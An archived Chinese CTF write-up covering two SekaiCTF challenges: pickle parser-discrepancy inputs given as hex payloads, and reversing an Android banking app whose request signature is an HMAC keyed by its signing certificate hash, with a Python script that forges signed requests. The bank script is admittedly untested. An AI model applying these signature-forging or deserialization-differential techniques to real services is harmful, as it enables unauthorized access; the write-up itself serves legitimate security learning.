---
title: SekaiCTF-misc
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2025/12/10/sekaictf-misc
published_at: '2025-12-10'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: SekaiCTF-misc Discrepancy If you've neve…
license: 版权归原作者所有
content_hash: sha256:a7037f98e93eecf4ca170f77cfe0cf6ed71619318d450f6b60333d4c4ee1c636
---

> **原文标题**：SekaiCTF-misc
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2025/12/10/sekaictf-misc>
> **发布日期**：2025-12-10 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2025年12月10日2025年12月10日[CTF WriteUp](https://grrchmy.cn/category/ctf-writeup/)

# SekaiCTF-misc

# Discrepancy

```bash
If you've never read the Pickle source code, now is the time.

Author: Legoclones

ncat --ssl discrepancy.chals.sekai.team 1337

discrepancy.zip
```

于是有以下附件：

```python
### IMPORTS ###
from pickle import _Unpickler as py_unpickler
from _pickle import Unpickler as c_unpickler
from pickletools import dis
from io import BytesIO
DEBUG = False

### HELPER FUNCTIONS ###
def py_pickle_wrapper(data: bytes) -> bool:
    """
    Wrapper function for Python's pickle.loads.
    """

    class SafePyUnpickler(py_unpickler):
        def find_class(self, module_name: str, global_name: str):   #不准映入标准库和全局变量
            print("no no no")
            exit(1)

    try:
        SafePyUnpickler(BytesIO(data)).load()
        return True
    except Exception:
        if DEBUG:
            print("Failed SafePyUnpickler")
        return False

def c_pickle_wrapper(data: bytes) -> bool:
    """
    Wrapper function for C's pickle.loads.
    """

    class SafeCUnpickler(c_unpickler):
        def find_class(self, module_name: str, global_name: str):
            print("no no no")
            exit(1)

    try:
        SafeCUnpickler(BytesIO(data)).load()
        return True
    except Exception:
        if DEBUG:
            print("Failed SafeCUnpickler")
        return False

def pickletools_wrapper(data: bytes) -> bool:
    """
    Wrapper function for pickletools.genops.
    """
    try:
        dis(data)
        return True
    except Exception:
        if DEBUG:
            print("Failed genops")
        return False

def get_input() -> bytes:
    inp = input("Pickle bytes in hexadecimal format: ")
    if inp.startswith("0x"):
        inp = inp[2:]

    b = bytes.fromhex(inp)[:8]
    return b

### MAIN ###
if __name__ == "__main__":
    # Check 1
    print("Check 1")
    b1 = get_input()
    if py_pickle_wrapper(b1) and c_pickle_wrapper(b1) and not pickletools_wrapper(b1):
        print("Passed check 1")
    else:
        print("Failed check 1")
        exit(1)

    # Check 2
    print("Check 2")
    b2 = get_input()
    if not py_pickle_wrapper(b2) and c_pickle_wrapper(b2) and pickletools_wrapper(b2):
        print("Passed check 2")
    else:
        print("Failed check 2")
        exit(1)

    # Check 3
    print("Check 3")
    b3 = get_input()
    if py_pickle_wrapper(b3) and not c_pickle_wrapper(b3) and pickletools_wrapper(b3):
        print("Passed check 3")
    else:
        print("Failed check 3")
        exit(1)

    # Check 4
    print("Check 4")
    b4 = get_input()
    if not py_pickle_wrapper(b4) and not c_pickle_wrapper(b4) and pickletools_wrapper(b4):
        print("Passed check 4")
    else:
        print("Failed check 4")
        exit(1)

    # Check 5
    print("Check 5")
    b5 = get_input()
    if not py_pickle_wrapper(b5) and c_pickle_wrapper(b5) and not pickletools_wrapper(b5):
        print("Passed check 5")
    else:
        print("Failed check 5")
        exit(1)

    # get flag
    print("All checks passed")
    FLAG = open("flag.txt", "r").read()
    print(FLAG)
```

从import部分我们得知引入了标准pickle（完全基于c写的），基于python语言写的_pickle和pickletools。

来详细看主要判断部分:

```python
    class SafePyUnpickler(py_unpickler):
        def find_class(self, module_name: str, global_name: str):
            print("no no no")
            exit(1)
```

创建了一个类，不准我们引入python中的库（防止直接直接读取flag）。

```python
def get_input() -> bytes:
    inp = input("Pickle bytes in hexadecimal format: ")
    if inp.startswith("0x"):
        inp = inp[2:]

    b = bytes.fromhex(inp)[:8]
    return b
```

截取输入字符前8个，即8bite。看main函数部分，总体来说就是要满足所有条件才能获得flag。

## check1

```python
 print("Check 1")
    b1 = get_input()
    if py_pickle_wrapper(b1) and c_pickle_wrapper(b1) and not pickletools_wrapper(b1):
        print("Passed check 1")
    else:
        print("Failed check 1")
        exit(1)
```

判断条件就是真，真，假。让pickletools为假，先看看pickletools_wrapper()函数：

```python
def pickletools_wrapper(data: bytes) -> bool:
    """
    Wrapper function for pickletools.genops.
    """
    try:
        dis(data)
        return True
    except Exception:
        if DEBUG:
            print("Failed genops")
        return False
```

传入的数据要经过dis()函数处理,去查看pickletools的dis()函数的部分源码,这里选择最简单的报错方法：

```python
# Check for correct memo usage.
if opcode.name in ("PUT", "BINPUT", "LONG_BINPUT", "MEMOIZE"):
    # ... 省略获取 memo_idx 的代码 ...
    if memo_idx in memo:
        errormsg = "memo key %r already defined" % arg
```

- **逻辑**：当遇到 PUT 或 BINPUT 等指令尝试把栈顶数据存入 Memo（记忆存储区）时，dis 会检查这个 memo_idx 是否已经在 memo 字典里了。如果已经存在，它就认为这是一个错误，抛出 ValueError。
- **差异**：
- **Pickle (Python/C)**：允许覆盖。比如你先让 memo[0] = “A”，后来又让 memo[0] = “B”，这是完全合法的，覆盖旧值即可。
- **Pickletools**：非常严格，它认为“你为什么要覆盖之前存好的东西？这肯定是生成 Pickle 的逻辑有问题”，于是直接报错。

**如何触发（Payload）**：
连续两次存储到同一个 Memo 索引。

- INT 1 -> BINPUT 0 -> INT 1 -> BINPUT 0 -> STOP
- **Hex**: 4b0171004b0171002e

**Payload 构造思路：**

1. 推入一个整数 (K\x00 -> 0)
2. 存入 Memo 0 (q\x00)
3. 再次存入 Memo 0 (q\x00) -> **Pickletools 在这里报错，但 Python/C 正常执行。**
4. 结束 (.)

kqq.

**Result**: 4b00710071002e (原始数据转为16进制)

```bash
Check 1
Pickle bytes in hexadecimal format: 4b00710071002e
    0: K    BININT1    0
    2: q    BINPUT     0
    4: q    BINPUT     0
Passed check 1
```

## Check2

```python
 # Check 2
    print("Check 2")
    b2 = get_input()
    if not py_pickle_wrapper(b2) and c_pickle_wrapper(b2) and pickletools_wrapper(b2):
        print("Passed check 2")
    else:
        print("Failed check 2")
        exit(1)
```

条件为假，真，真，查看py_pickle_wrapper():

```python
def py_pickle_wrapper(data: bytes) -> bool:
    """
    Wrapper function for Python's pickle.loads.
    """

    class SafePyUnpickler(py_unpickler):
        def find_class(self, module_name: str, global_name: str):   #不准映入标准库和全局变量
            print("no no no")
            exit(1)

    try:
        SafePyUnpickler(BytesIO(data)).load()
        return True
    except Exception:
        if DEBUG:
            print("Failed SafePyUnpickler")
        return False
```

没有什么特别有效的信息，参考文章https://github.com/python/cpython/issues/135573，文章汇报了一个BUG,简单来说python版本的`泡菜库`会对传入栈的数据进行extend方法,但是None 类型（NoneType）根本没有 extend 方法，所以传入none参数会报错。C语言写的泡菜库遇到None会提前结束，返回0。所以python泡菜库会报错，但是C语言泡菜库不报错。

### 构造paylaod

首先，我们需要知道这个只有 4 个字节的 Payload 在虚拟机里做了什么。

指令序列：

1. **N (NONE)**: 向栈顶推入一个 None 对象。
   – *Stack*: [None]
2. **( (MARK)**: 向栈顶推入一个标记对象（或者在 C 里记录栈偏移量），用于标记接下来的列表元素的开始位置。
   – *Stack*: [None, MARK]
3. **e (APPENDS)**: 这是核心指令。它的作用是“将 MARK 之后的所有元素，extend 到 MARK 之前的那个列表对象里”。
   – 它会弹出 MARK 和它后面的所有东西（这里后面没东西，是空的）。
   – 然后取出此时栈顶的对象（也就是 None）。
   – 试图执行类似 list_obj.extend(items) 的操作。
4. **. (STOP)**: 结束。

```bash
N(e.
4e28652e
```

## check3

```python
# Check 3
    print("Check 3")
    b3 = get_input()
    if py_pickle_wrapper(b3) and not c_pickle_wrapper(b3) and pickletools_wrapper(b3):
        print("Passed check 3")
    else:
        print("Failed check 3")
        exit(1)
```

C语言写的泡菜库要报错，其他的不报错。（我觉得哈基米讲的非常清楚，直接引用了。）

附上源码链接[cpython/Modules/_pickle.c at main · python/cpython](https://github.com/python/cpython/blob/main/Modules/_pickle.c)

参考漏洞报告：[pickle `load_build` function checks if `state` is None, not False · Issue #128965 · python/cpython](https://github.com/python/cpython/issues/128965)

### BUIL指令：

BUILD (b) 指令用于在对象创建后恢复其状态（也就是调用 **setstate** 或更新 **dict**）。它期望栈顶有两个元素：[对象, 状态]

### 源码对比

python版本的泡菜库：

```python
# state 是栈顶弹出的状态对象
if state:
    # 执行恢复状态的逻辑
```

C语言的泡菜库：

```c
if (state != Py_None) {
    // 执行恢复状态的逻辑
}
```

在 C 语言中，它只检查 state 是不是 None。如果 state 是空列表 []，它显然**不是 None**，条件为 **真 (True)**，代码块会被**执行**。

如果我们构造一个 Payload，使得 state 是一个**空列表 []**：

1. **Python 流程**:
   – 栈状态: [对象, []]
   – 执行 BUILD: 检查 if [] -> False。
   – **结果**: 直接跳过状态更新，什么都不做，继续执行后续指令。**成功 (True)**。
2. **C 语言流程**:
   – 栈状态: [对象, []]
   – 执行 BUILD: 检查 if [] != None -> True。
   – **进入逻辑**: 它试图用这个空列表 [] 去更新对象的 **dict** 或者调用 **setstate**。
   – **崩溃**: 列表 [] 既不是字典（不能更新 **dict**），通常也不符合 **setstate** 的参数要求。C 代码在尝试操作时会抛出 TypeError 或 UnpicklingError，导致解析失败。**失败 (False)**。
3. **Pickletools**:
   – 静态分析认为语法结构合法。**成功 (True)**。

### 3. Payload 构造

我们需要在栈上放两个东西：一个对象，一个空列表作为状态。为了简单，对象我们也可以用空列表。

paylaod:

1. ] (EMPTY_LIST): 推入一个空列表作为对象。
   – Stack: [ [] ]
2. ] (EMPTY_LIST): 推入一个空列表作为状态。
   – Stack: [ [], [] ]
3. b (BUILD): 执行构建操作。
   – Python: 发现状态是空的，跳过。
   – C: 发现状态不是 None，尝试用空列表去更新空列表，报错。
4. . (STOP): 结束。

最后：5d5d622e

## check4

前两个都错，最后一个对。

尝试前两个指令相结合：

`]]bN(e.`

paylaod: 5d5d624e28652e

其实不行，虽然能让前两个报错，但是最后面也报错。

### 必杀技：执行不可调用的对象 (REDUCE)

我们可以使用 REDUCE (R) 指令。

- **作用**：它取出栈顶的一个元组作为参数，取出栈顶第二个对象作为函数，然后执行 函数(*参数)。
- **Pickletools (静态分析)**：它看到 REDUCE，只是简单地模拟“弹出两个，推入一个结果”。它**不关心**那个“函数”到底是不是真的函数，也不关心能不能运行。
- **Python/C (运行时)**：它们会真的去执行调用。如果我们给它一个整数或 None 让它当函数跑，它们就会报 TypeError 并崩溃。

### 构造 Payload (Check 4)

我们要执行类似 None() 的操作。

1. N (NONE): 推入 None。
   – Hex: **4e**
2. ) (EMPTY_TUPLE): 推入一个空元组 () 作为参数。
   – Hex: **29**
3. R (REDUCE): 执行 None(*()) 即 None()。
   – **Python/C**: 崩溃！(TypeError: ‘NoneType’ object is not callable) -> **False**
   – **Tools**: 模拟弹出 None 和 ()，推入一个“结果”占位符。 -> **继续**
   – Hex: **52**
4. . (STOP): 弹出那个“结果”占位符并结束。
   – **Tools**: 栈空了，完美。 -> **True**
   – Hex: **2e**

Check 4 最终答案

请输入：
4e29522e

## check5

python泡菜库报错，c不报错，泡菜工具库报错。

尝试 N(eN.

N:填充一个空列表[]，让栈里面存留空列表

即输入4e28654e2e

完美通过

最后：

```bash
D:\Python\python.exe C:\Users\Tian\Downloads\discrepancy\src\discrepancy.py
Check 1
Pickle bytes in hexadecimal format: 4b00710071002e
    0: K    BININT1    0
    2: q    BINPUT     0
    4: q    BINPUT     0
Passed check 1
Check 2
Pickle bytes in hexadecimal format: 4e28652e
    0: N    NONE
    1: (    MARK
    2: e        APPENDS    (MARK at 1)
    3: .    STOP
highest protocol among opcodes = 1
Passed check 2
Check 3
Pickle bytes in hexadecimal format: 5d5d622e
    0: ]    EMPTY_LIST
    1: ]    EMPTY_LIST
    2: b    BUILD
    3: .    STOP
highest protocol among opcodes = 1
Passed check 3
Check 4
Pickle bytes in hexadecimal format: 4e29522e
    0: N    NONE
    1: )    EMPTY_TUPLE
    2: R    REDUCE
    3: .    STOP
highest protocol among opcodes = 1
Passed check 4
Check 5
Pickle bytes in hexadecimal format: 4e28654e2e
    0: N    NONE
    1: (    MARK
    2: e        APPENDS    (MARK at 1)
    3: N    NONE
    4: .    STOP
highest protocol among opcodes = 1
Passed check 5
All checks passed
flag{test_flag}

进程已结束，退出代码为 0
```

这个题质量很高。

# Sekai Bank

```bash
让我向你介绍Sekai Bank！

注意：这是一个Android漏洞利用挑战，要求你创建一个漏洞利用应用程序（.apk）。一旦你创建了一个可工作的漏洞利用，请将其提交给下方的POC测试者。建议你在提交之前在本地验证漏洞利用是否正常工作。

目标：你需要从用户admin那里盗取一百万，admin是POC测试者认证的Sekai Bank用户。请不要对后端进行渗透测试，因为这样不会得到结果；这是一个纯粹的Android漏洞利用挑战。如果你的漏洞利用成功，旗帜将显示在交易历史中。

POC测试流程：
1. 漏洞应用（Sekai Bank）将被启动。
2. 它将作为用户admin进行认证并创建两个交易。第一个交易是即时交易，第二个交易是延迟交易（将在交易提交后5分钟内发送）。
3. 漏洞利用应用（你的POC）将被启动。
4. 你的POC将有最多5分钟的时间运行漏洞利用。
5. 最终的屏幕截图将由POC测试提供。

作者：Marc

⚠警告⚠
尝试批量创建账户并累积总计一百万，然后转移它，不会给你旗帜。只有当用户admin向目标用户发送一百万时，旗帜才会被发送。
```

贴上安卓逆向工具：[jadx最新版1.4.7各平台下载 – 知乎](https://zhuanlan.zhihu.com/p/654602563)

用jadx-gui打开apk,在com目录，找到network，找到getFlag部分：

![image-20251209205632748](./images/02.webp)

```java
  @POST("flag")
    Call<String> getFlag(@Body FlagRequest flagRequest)
```

查看文件头import部分，找到获取Flag的方法`com.sekai.bank.network.ApiService.getFlag`：

![image-20251209205916165](./images/03.webp)

双击进入com.sekai.bank.network.ApiService.getFlag：

```java
package com.sekai.bank.models.requests;

/* loaded from: classes2.dex */
public class FlagRequest {
    private boolean unmask_flag;

    public FlagRequest(boolean z) {
        this.unmask_flag = z;
    }

    public boolean getUnmaskFlag() {
        return this.unmask_flag;
    }

    public void setUnmaskFlag(boolean z) {
        this.unmask_flag = z;
    }
}
```

按照大佬[SekaiCTF 2025 Sekai Bank WriteUp分析 打开NP管理器反编译APK 找到获取Flag的方法 – 掘金](https://juejin.cn/post/7539217631686787135)的方法，先登录，通过`ProxyPin`抓包看看请求体，然后找到一个参数：`X-Signature`，由于远程服务器已经关闭，只能拿大佬的图来作为演示:

![image-20251209223130098](./images/04.webp)

去jadx里面搜索`X-Signature`:

类名搜索，然后扩大搜索条件就能找到X-Signature

![image-20251209223721653](./images/05.webp)

转到：

![image-20251209223805912](./images/06.webp)

贴出`generateSignature`部分的代码：

```
 private String generateSignature(Request request) throws IOException, GeneralSecurityException {
            Signature[] signatureArr;
            String str = request.method() + "/api".concat(getEndpointPath(request)) + getRequestBodyAsString(request);
            SekaiApplication sekaiApplication = SekaiApplication.getInstance();
            PackageManager packageManager = sekaiApplication.getPackageManager();
            String packageName = sekaiApplication.getPackageName();
            try {
                if (Build.VERSION.SDK_INT >= 28) {
                    PackageInfo packageInfo = packageManager.getPackageInfo(packageName, 134217728);
                    SigningInfo signingInfo = packageInfo.signingInfo;
                    if (signingInfo != null) {
                        if (signingInfo.hasMultipleSigners()) {
                            signatureArr = signingInfo.getApkContentsSigners();
                        } else {
                            signatureArr = signingInfo.getSigningCertificateHistory();
                        }
                    } else {
                        signatureArr = packageInfo.signatures;
                    }
                } else {
                    signatureArr = packageManager.getPackageInfo(packageName, 64).signatures;
                }
                if (signatureArr != null && signatureArr.length > 0) {
                    MessageDigest messageDigest = MessageDigest.getInstance("SHA-256");
                    for (Signature signature : signatureArr) {
                        messageDigest.update(signature.toByteArray());
                    }
                    return calculateHMAC(str, messageDigest.digest());
                }
```

这段代码揭示了 Sekai Bank 最核心的防护机制：**它使用 APK 签名的 SHA-256 哈希值作为密钥（Key），对请求内容进行 HMAC 加密签名**

根据代码：

```java
String str = request.method() + "/api".concat(getEndpointPath(request)) + getRequestBodyAsString(request)
```

和密钥生成逻辑，我们需要凑齐以下三样东西：

#### A. 待签名字符串 (str)

它是三个部分的拼接（**中间没有任何空格或分隔符**）：

1. **Method**: POST
2. **Path**: /api/flag (代码强制拼了 /api，而 Retrofit 注解是 flag)
3. **Body**: {“unmask_flag”:true} (注意：Retrofit/Gson 默认生成的 JSON 通常没有空格)

拼接结果：
POST/api/flag{“unmask_flag”:true}

#### B. 签名密钥 (Key)

代码显示：messageDigest.update(signature.toByteArray()) 然后 messageDigest.digest()。
这意味着：**Key = 原始 APK 签名证书的 SHA-256 哈希值（二进制字节）**。

#### C. 加密算法

calculateHMAC 通常是 **HmacSHA256**。

获取 APK 的证书指纹 (SHA-256)：

直接在jadx-gui中查看即可

![image-20251210183452221](./images/07.webp)

```bash
MD5 签名: FC AB 4A F1 F7 41 1B 4B A7 0E C2 FA 91 5D EE 8E
SHA-1 签名: 2C 97 60 EE 96 15 AD AB DE E0 E2 28 AE D9 1E 3D 4E BD EB DF
SHA-256 签名: 3F 3C F8 83 0A CC 96 53 0D 55 64 31 7F E4 80 AB 58 1D FC 55 EC 8F E5 5E 67 DD DB E1 FD B6 05 BE
```

最后paylaod:

```python
import hmac
import hashlib
import requests

# ================= 配置区域 =================

# 1. 这里的 SHA256 就是你截图里获取到的！
#    我帮你抄下来了，直接用即可
CERT_SHA256 = "3F 3C F8 83 0A CC 96 53 0D 55 64 31 7F E4 80 AB 58 1D FC 55 EC 8F E5 5E 67 DD DB E1 FD B6 05 BE"

# 2. 目标服务器地址
#    请修改为你搭建的题目环境 IP 和端口
#    (如果你是在本机 Docker 运行，通常是 localhost:1337 或 127.0.0.1:8000)
#    (如果你是在模拟器里测试连电脑，IP 还是你之前找到的 10.141.135.136)
TARGET_IP = "10.141.135.136"
TARGET_PORT = "8080"  # 请务必确认端口号！SekaiCTF 题目通常是 5000 或 1337

# ===========================================

def exploit():
    # --- 步骤 1: 准备密钥 (Key) ---
    # 将 Hex 字符串转为二进制字节，这就是 HMAC 的 Key
    clean_hex = CERT_SHA256.replace(":", "").replace(" ", "")
    secret_key = bytes.fromhex(clean_hex)
    print(f"[*] 密钥 (Hex): {clean_hex[:10]}...")

    # --- 步骤 2: 准备待签名字符串 ---
    # 逻辑: method + /api + path + body
    # 必须严格匹配，包括 JSON 不能有空格
    method = "POST"
    # 注意：代码里强制拼接了 /api，而 Retrofit 的 @POST("flag") 通常对应 /flag
    # 所以签名路径是 /api/flag
    sign_path = "/api/flag"

    # Body 必须是紧凑型 JSON (无空格)
    json_body = '{"unmask_flag":true}'

    data_to_sign = f"{method}{sign_path}{json_body}"
    print(f"[*] 待签名串: {data_to_sign}")

    # --- 步骤 3: 计算 X-Signature ---
    # 假设 calculateHMAC 使用的是 HmacSHA256
    signature = hmac.new(
        secret_key,
        data_to_sign.encode('utf-8'),
        hashlib.sha256
    ).hexdigest()
    print(f"[*] 生成签名: {signature}")

    # --- 步骤 4: 发送请求 ---
    # 实际请求的 URL (通常不需要 /api 前缀，取决于 BaseURL 设置)
    # 如果 BaseURL 是 http://host/api/，那这里就是 flag
    # 如果 BaseURL 是 http://host/，那这里可能是 flag 或 api/flag
    # 保险起见，我们假设是 /flag (Retrofit注解)
    # 如果 404，请尝试改为 /api/flag
    request_url = f"http://{TARGET_IP}:{TARGET_PORT}/flag"

    headers = {
        "Content-Type": "application/json; charset=UTF-8",
        "X-Signature": signature,
        "User-Agent": "SekaiBank/1.0"
    }

    print(f"[*]正在发送请求至: {request_url}")
    try:
        response = requests.post(request_url, data=json_body, headers=headers, timeout=5)
        print("-" * 30)
        print(f"状态码: {response.status_code}")
        print(f"响应体: {response.text}")
        print("-" * 30)

        if "SEKAI{" in response.text:
            print("\n✅ 成功拿到 Flag！")
        else:
            print("\n❌ 未找到 Flag，请检查：")
            print("1. 目标 URL 路径是否正确 (尝试把代码里的 request_url 改成 /api/flag)")
            print("2. 端口号是否正确")

    except Exception as e:
        print(f"\n❌ 连接失败: {e}")
        print("如果是 Connection refused，说明服务器没开或端口填错了。")

if __name__ == "__main__":
    exploit()
```

由于服务器已经关闭，不知能否成功实现，但是思路没问题，大佬的文章的思路就是这样做的（[SekaiCTF 2025 Sekai Bank WriteUp分析 打开NP管理器反编译APK 找到获取Flag的方法 – 掘金](https://juejin.cn/post/7539217631686787135#heading-0)）只是在这里，我换成了自动化脚本，而大佬是手动抓包然后POST

当然我有dockerflie文件，但是涉及到修改apk的问题，会导致签名发生改变，从而无法得到结果。

[SekaiCTF-misc](https://grrchmy.cn/2025/12/10/sekaictf-misc/)
<https://grrchmy.cn/2025/12/10/sekaictf-misc/>

作者
:   清屿

发布于
:   2025年12月10日

更新于
:   2025年12月10日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#MISC](https://grrchmy.cn/tag/misc/)
[#SekaiCTF](https://grrchmy.cn/tag/sekaictf/)
